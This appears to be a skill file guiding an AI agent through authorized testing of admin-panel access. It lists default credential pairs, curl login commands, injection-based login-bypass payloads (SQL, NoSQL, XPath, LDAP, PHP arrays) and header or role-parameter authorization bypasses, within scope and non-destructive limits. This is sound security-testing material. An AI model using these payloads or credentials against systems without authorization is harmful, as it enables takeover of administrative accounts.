---
id: access-admin-panel
name: Access Admin Panel
description: "Admin panel access: discovery, default credentials, authentication bypass (SQLi/NoSQL/XPath/LDAP/array-params/response-manip), and authorization bypass (header/path/method/IDOR) — non-destructive proof only."
aliases: [access-admin-panel, admin-panel, admin-access, admin-bypass]
triggers: [admin panel, admin login, admin bypass, default credentials, admin access, x-original-url, admin authorization bypass]
route: auth
---

# Access Admin Panel

<!-- Authority: AGENTS.md > prioritization.md > this skill. Do not weaken scope, evidence or FP gates. -->
<!-- Tool watchdog applies: any brute-force / wordlist run > 5 minutes triggers the check below. -->
<!-- OOB uses only the user-provided Collaborator/Interactsh domain. Never self-trigger. -->
<!-- Stop at first proof: authenticated admin session OR admin-gated resource fetched. -->
<!-- No destructive proofs: no real user deletion, no config change; proof = read an admin-only page. -->
<!-- Respect lockout: documented defaults only, never a spray. Stop on lockout response. -->

## When to use

An admin panel, management console, or privileged interface is in scope and you
need to prove access.

Also use when:

- A login page returns a different response for admin vs user.
- A session cookie or JWT contains a `role`/`isAdmin` claim.
- A UI hides admin routes but the API exposes them.
- A header (`X-Original-URL`, `X-Rewrite-URL`) might control routing.
- Default credentials are plausible (Tomcat, Jenkins, WordPress, phpMyAdmin, Grafana, etc.).

Out of scope (load the listed skill):

- Generic login bypass (SQLi deep ladder) → `sql-injection`
- JWT forging → `jwt`
- OAuth flow abuse → `oauth`
- IDOR on user objects → `idor-access-control`

## Preconditions

- Scope confirmed by `runtime_preflight.py` with explicit `--scope` patterns.
- A test account you control (never a real admin).
- Baseline admin login page (raw, timestamped).
- Authorization to test default credentials (check program policy — some forbid).
- Stop condition written: first admin session or admin-gated resource fetched, then stop.
- Tool watchdog armed (see below).

## Tool watchdog (mandatory rule)

Any command running **more than 5 minutes** triggers:

1. Is it producing output? Inspect log, stdout, `ps -o pid,etime,pcpu,pmem,cmd -p <pid>`, `lsof -p <pid>`.
2. Is it stuck? No new lines in 60s, CPU ~0%, network idle.
3. **Ask the user before killing.** Report: elapsed, last output line, suspected cause, exact kill command.
4. On approval: `SIGTERM`, wait 10s, then `SIGKILL`.
5. Record in `notes/session-bootstrap.md`: tool, start UTC, kill UTC, reason, evidence path.

Applies to `ffuf`/`gobuster`/`nuclei`/custom brute scripts.

## Phase 0 — Discover the admin panel

### Common paths

```text
/admin
/administrator
/wp-admin
/wp-login.php
/manager/html (Tomcat)
/phpmyadmin
/console
/login
/admin/login.php
/dashboard
/backend
/internal
```

- [ ] Fingerprint the tech stack first (`Server`, `X-Powered-By`).
- [ ] Check `robots.txt`, `sitemap.xml` for hidden admin paths.
- [ ] Grep JS bundles for `admin`, `login`, `auth`, `dashboard`.
- [ ] Check page source comments for credentials or paths.
- [ ] Confirm it's the **real** login (title, CSRF field, branding), not a 404 stub.

### Access without login (forced browsing)

- [ ] Try the admin dashboard URL directly without a session.
- [ ] Try `/admin/users`, `/api/admin/`, `/admin/config` directly.
- [ ] A 200 with admin content = unprotected function.

## Phase 1 — Default credentials (bounded)

Only documented defaults. Respect program policy and lockout.

### Common pairs

```text
admin:admin
admin:password
admin:admin123
admin:123456
administrator:password
root:root
root:toor
tomcat:tomcat
tomcat:s3cret
manager:manager
```

### Technology-specific

| App | Username | Password |
| --- | --- | --- |
| Tomcat | admin, tomcat, manager | admin, tomcat, s3cret, manager |
| Jenkins | admin | admin, password |
| WordPress | admin | admin, password |
| Joomla | admin | admin |
| phpMyAdmin | root | (blank), root |
| Grafana | admin | admin |
| WebLogic | weblogic, admin | weblogic, welcome1 |

### Test carefully

```bash
curl -s -o /dev/null -w "%{http_code}" -u admin:admin "https://target/manager/html"
curl -s -X POST "https://target/admin/login.php" -d "username=admin&password=admin" -w "\n%{http_code}"
```

- [ ] Verify success by fetching an admin-gated resource (user list, settings), not just a 302.
- [ ] Stop on lockout response.
- [ ] Valid password + MFA prompt = not admin access; report as weak-cred gated by MFA.

## Phase 2 — Authentication bypass (login form)

### SQL injection

```sql
' OR '1'='1
' OR 1=1-- -
admin'-- -
' OR 1=1 LIMIT 1 -- -
```

- [ ] Test username and password separately.
- [ ] `' OR 1=1 LIMIT 1 -- -` matches the first row (often admin) when the query requires exactly one row [citation:1].
- [ ] Deep payload ladder → `sql-injection`.

### NoSQL injection (MongoDB-backed)

```json
{"username":{"$ne":""},"password":{"$ne":""}}
{"username":{"$gt":""},"password":{"$gt":""}}
{"username":{"$regex":"^a"},"password":"known_password"}
```

- [ ] If `{"$ne":""}` returns 500, the operator passed through but bcrypt crashed.
- [ ] Pivot: inject into username with a real password string: `{"username":{"$regex":"^t"},"password":"test"}` [citation:1].
- [ ] Deep ladder → cross-ref `api-testing` (NoSQL section).

### XPath injection (XML-backed)

```text
' or '1'='1
' or ''='
admin' or '1'='2
'or contains(.,'adm') or'
```

- [ ] XPath has no comment terminator; keep the expression valid [citation:1].
- [ ] `admin' or '1'='2` selects a known account, ignores password [citation:1].

### LDAP injection

```text
*
*)(&
admin)(&)
admin))(|(|
```

- [ ] Wildcard `*` matches all; `admin)(&)` breaks the filter [citation:1].
- [ ] Deep ladder → cross-ref `api-testing` (LDAP if present).

### PHP array / type juggling

```text
user[]=a&pwd=b
user=a&pwd[]=b
user[]=a&pwd[]=b
```

- [ ] Submitting `password[]=admin` makes `strcmp()` return `NULL`, which the login logic treats as a match [citation:1].
- [ ] Test on PHP < 8.0 where `strcmp` returns `NULL` on array [citation:1].

### Response manipulation

```text
200 -> 302
failed -> success
error -> success
403 -> 200
403 -> 302
false -> true
```

- [ ] Change the response in the proxy; does the client-side gate open?
- [ ] Confirm with a server-side admin request before claiming (client-only manipulation is not a finding).

### Remove the password parameter

- [ ] Intercept login, remove password entirely, forward.
- [ ] If the server fails open (PHP null pointer / missing check) → authenticated [citation:1].
- [ ] Requires a valid username (enumeration or known).

## Phase 3 — Authorization bypass (after login)

### Header-based routing bypass

```text
X-Original-URL: /admin
X-Rewrite-URL: /admin
X-Forwarded-For: 127.0.0.1
X-Forwarded-Host: 127.0.0.1
```

- [ ] Add `X-Original-URL: /admin` to a request to `/` — does the proxy route to admin? [citation:1].
- [ ] `X-Forwarded-For: 127.0.0.1` may bypass IP allowlists [citation:1].
- [ ] Test one header at a time; log every variant.

### Method / path bypass

- [ ] `GET /admin` blocked → try `POST /admin`, `HEAD /admin`, `PUT /admin`.
- [ ] Path case: `/ADMIN`, `/Admin`.
- [ ] Trailing slash: `/admin/`, `/admin/`.
- [ ] Encoded: `/%61dmin`, `/%2e/admin`.
- [ ] `X-HTTP-Method-Override: GET`.

### IDOR on admin resources

- [ ] Change `role=user` → `role=admin` in the profile update.
- [ ] Change `isAdmin=false` → `true` in local storage / JWT claim.
- [ ] Change `userId` to the admin's ID on an admin-only endpoint.
- [ ] Cross-ref `idor-access-control` for the full matrix.

## Phase 4 — Confirm access (proof)

- [ ] Fetch an admin-gated resource (user list, settings, plugin list).
- [ ] Confirm the response contains admin-only data, not a shell or redirect.
- [ ] Capture: raw login request/response (`Set-Cookie`), admin-page fetch with content.
- [ ] A 302 to dashboard alone is weaker — retrieve an admin-gated page [citation:1].
- [ ] Stop at first proof; do not delete/modify real data.

## High-value signals

- Admin dashboard loads without a session (unprotected function).
- Default credentials succeed (verified by admin-gated page).
- SQLi `' OR 1=1 LIMIT 1 -- -` returns an admin session.
- NoSQL `{"$regex":"^t"}` + known password returns an admin JWT.
- `password[]=admin` bypasses `strcmp()` on PHP < 8.0.
- `X-Original-URL: /admin` reaches the admin panel.
- `X-Forwarded-For: 127.0.0.1` bypasses IP allowlist.
- `role=admin` accepted in profile update.

## Evidence

- Admin panel URL + discovery source (robots, JS, direct).
- Raw login request/response with `Set-Cookie` (redacted).
- The exact bypass payload (SQLi/NoSQL/array/header).
- An admin-gated page fetch with sensitive content (redacted).
- For default creds: the pair used + the admin page fetched.
- One-sentence impact statement and stop point.
- Redact cookies, tokens, PII; keep raw locally.

## False positives

- Reachable login panel but no valid credentials (exposure, not compromise).
- Valid password + MFA prompt = not admin.
- 302 to dashboard without admin content (weaker proof).
- Client-side response manipulation the server does not trust (confirm next request).
- `X-Original-URL` reflected but ignored by the proxy.
- SQLi payload returns 500 (crash, not bypass).
- Default creds rejected by lockout (not compromised).
- WAF block page mistaken for login page.

## Learning engine hooks (optional, recommended)

- `during_testing` signals: `admin_panel_unprotected`, `admin_default_creds`,
  `admin_sqli_bypass`, `admin_nosql_bypass`, `admin_xpath_bypass`,
  `admin_ldap_bypass`, `admin_array_type_juggling`, `admin_response_manip`,
  `admin_x_original_url_bypass`, `admin_xff_bypass`, `admin_role_param`.
- `after_finding` severity calibrated by `prioritization.md`; non-confirmed capped at P2.

## Promotion & FP gate

- Never promote past `OBSERVATION` without reproducing twice from a clean session.
- Apply the ten-question FP gate in `prioritization.md` §17.3 before any report.
- Stop at the first admin session or admin-gated resource fetched.
- No destructive proofs: no real user deletion, no config change; proof = read an admin-only page.
- Default credentials: documented pairs only, respect lockout, stop on lockout.
- Response manipulation: confirm server-side before claiming.

## Reporting

Describe the admin panel URL, the bypass used (default creds / SQLi / NoSQL /
array-params / header / role param), and the admin-gated resource reached.
Include the raw login request/response, the admin-page fetch, and the exact
payload. Recommend: remove default accounts, parameterized queries, strict type
validation, server-side authorization on every admin route, ignore client-supplied
`X-Original-URL`, and enforce IP allowlists at the network layer.
